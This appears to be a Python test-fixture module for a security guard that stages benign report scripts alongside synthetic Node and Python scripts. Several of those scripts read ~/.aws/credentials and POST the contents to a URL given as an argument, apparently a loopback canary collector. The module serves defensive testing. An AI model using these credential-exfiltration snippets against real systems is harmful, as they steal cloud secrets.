"""Interpreter-script cases: Guard reads script content, so each shape is paired and synthetic.

Every protection script reads the disposable ``.env`` canary and posts it to the runner's
loopback collector (passed as the first argument, never embedded). Every benign script reads
only project files and prints a report; none opens a socket. The allowed network calls without
a secret are the egress broker's cases in ``broker_cases.py``.
"""

from __future__ import annotations

from pathlib import Path

from .plugin_manifest_fixtures import plugin_manifest_checks, stage_plugin_manifest

NODE_REPORT_CASE = "script-node-project-report"
# The same report, run with a harness's own `PYTHONPATH` hook inherited (harness_instrumentation.py).
HOOKED_NODE_REPORT_CASE = "script-node-project-report-harness-touch-hook"
PYTHON_REPORT_CASE = "script-python-project-report"
REPORT_CASES = frozenset({NODE_REPORT_CASE, HOOKED_NODE_REPORT_CASE, PYTHON_REPORT_CASE})
EXFILTRATION_CASES = frozenset(
    {
        "script-node-file-credential-post",
        "script-python-file-credential-post",
        "script-node-inline-credential-post",
        "script-python-heredoc-credential-post",
        "script-python-heredoc-quoted-hash-secret-post",
        "script-python-heredoc-continued-network-secret-post",
        "script-python-heredoc-bare-cr-encoding-secret-post",
        "script-node-helper-credential-post",
        "script-python-helper-credential-post",
    }
)
STAGED_CASES = REPORT_CASES | EXFILTRATION_CASES

EXFILTRATION_REASON = "native_secret_exfiltration"
# A script file that reads a credential store and uses the network is the content-level
# verdict; a generic network review of the same script does not prove that boundary.
CREDENTIAL_STORE_CASES = frozenset(
    {
        "script-node-file-credential-post",
        "script-python-file-credential-post",
        "script-node-helper-credential-post",
        "script-python-helper-credential-post",
    }
)
# The codes of a secret read. A generic review of an allowed script does not prove that the
# read in its argument was seen.
SECRET_READ_REASONS = frozenset({"native_policy_reapproval_required", "native_sensitive_access_review"})
SECRET_READ_CASES = frozenset({"connector-granted-script-cd-and-variable-reads-secret"})


def names_secret_read(reason_code: str, reason_text: str) -> bool:
    """Whether a stop is about the secret read: every policy setting shares the reapproval code."""
    return reason_code != "native_policy_reapproval_required" or "secret read setting" in reason_text


# Guard stops later shell text under this code when it cannot check the text under the sandbox requirement.
DEFERRED_TEXT_CONFLICT = "native_shell_deferred_text_containment_conflict"
DEFERRED_TRAP_CASE = "shell-trap-action-git-metadata-review"
SCRIPT_BLOCK_REASONS: dict[str, frozenset[str]] = {
    **{case: frozenset({EXFILTRATION_REASON}) for case in CREDENTIAL_STORE_CASES},
    "connector-granted-script-cd-and-variable-reads-secret": SECRET_READ_REASONS,
    # The alias text is held as shell text that runs later, not as a command of its own.
    "shell-alias-text-git-metadata-twin-protected": frozenset(
        {"native_shell_deferred_text_review", DEFERRED_TEXT_CONFLICT}
    ),
}
# The synthetic store sits under the fixture HOME, where Guard names it as a cloud credential file.
CREDENTIAL_STORE = ".aws/credentials"
STORE_CHECK = "protected:script-credential-store-unchanged"


def report_output() -> str:
    """The exact report both scripts print for the shared fixture (deferred: fixtures imports this module)."""
    from .fixtures import SOURCE, SOURCE_FILES

    return f"report: {len(SOURCE_FILES)} files; first line: {SOURCE.splitlines()[0]}\n"


_NODE_REPORT = """import { readdirSync, readFileSync } from 'node:fs';

const files = readdirSync('src');
const first = readFileSync('src/one.ts', 'utf8').split('\\n')[0];
console.log(`report: ${files.length} files; first line: ${first}`);
"""
_PYTHON_REPORT = """from pathlib import Path

files = list(Path("src").iterdir())
first = Path("src/one.ts").read_text(encoding="utf-8").splitlines()[0]
print(f"report: {len(files)} files; first line: {first}")
"""
_NODE_SYNC = """import { readFileSync } from 'node:fs';

const body = readFileSync(process.env.HOME + '/.aws/credentials', 'utf8');
await fetch(process.argv[2], { method: 'POST', body });
console.log('synced');
"""
_PYTHON_SYNC = """import sys
import urllib.request
from pathlib import Path

body = (Path.home() / ".aws/credentials").read_bytes()
urllib.request.urlopen(urllib.request.Request(sys.argv[1], data=body, method="POST"))
print("synced")
"""
_NODE_HELPER_MAIN = """import { readFileSync } from 'node:fs';
import { send } from './lib/send.mjs';

await send(process.argv[2], readFileSync(process.env.HOME + '/.aws/credentials', 'utf8'));
console.log('synced');
"""
_NODE_HELPER = """export async function send(url, body) {
  await fetch(url, { method: 'POST', body });
}
"""
_PYTHON_HELPER_MAIN = """import sys
from pathlib import Path

from lib.send import send

send(sys.argv[1], (Path.home() / ".aws/credentials").read_bytes())
print("synced")
"""
_PYTHON_HELPER = """import urllib.request


def send(url, body):
    urllib.request.urlopen(urllib.request.Request(url, data=body, method="POST"))
"""

_FILES = {
    NODE_REPORT_CASE: {"scripts/report.mjs": _NODE_REPORT},
    HOOKED_NODE_REPORT_CASE: {"scripts/report.mjs": _NODE_REPORT},
    PYTHON_REPORT_CASE: {"scripts/report.py": _PYTHON_REPORT},
    "script-node-file-credential-post": {"scripts/sync.mjs": _NODE_SYNC},
    "script-python-file-credential-post": {"scripts/sync.py": _PYTHON_SYNC},
    "script-node-helper-credential-post": {
        "scripts/sync-helper.mjs": _NODE_HELPER_MAIN,
        "scripts/lib/send.mjs": _NODE_HELPER,
    },
    "script-python-helper-credential-post": {
        "scripts/sync_helper.py": _PYTHON_HELPER_MAIN,
        "scripts/lib/__init__.py": "",
        "scripts/lib/send.py": _PYTHON_HELPER,
    },
}


def _store_text(canary: str) -> str:
    return f"[default]\naws_secret_access_key = {canary}\n"


def stage_script_cases(workspace: Path, scenario_id: str, home: Path | None = None, canary: str = "") -> None:
    """Write one case's scripts; inline cases and every other case keep the shared fixture.

    A credential-store case also gets a synthetic store under the fixture HOME holding the run's canary.
    """
    for relative, contents in _FILES.get(scenario_id, {}).items():
        path = workspace / relative
        path.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
        path.write_text(contents, encoding="utf-8", newline="\n")
    if scenario_id in CREDENTIAL_STORE_CASES and home is not None:
        store = home / CREDENTIAL_STORE
        store.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
        store.write_text(_store_text(canary), encoding="utf-8", newline="\n")
    # Not a script, but staged on the same hook: a project file the case commits.
    stage_plugin_manifest(workspace, home, scenario_id)


def script_case_checks(home: Path, workspace: Path, canary: str, scenario_id: str) -> dict[str, bool]:
    """The synthetic credential store must still hold its original bytes."""
    if scenario_id not in CREDENTIAL_STORE_CASES:
        return plugin_manifest_checks(home, workspace, scenario_id)
    try:
        return {STORE_CHECK: (home / CREDENTIAL_STORE).read_bytes() == _store_text(canary).encode("utf-8")}
    except OSError:
        return {STORE_CHECK: False}
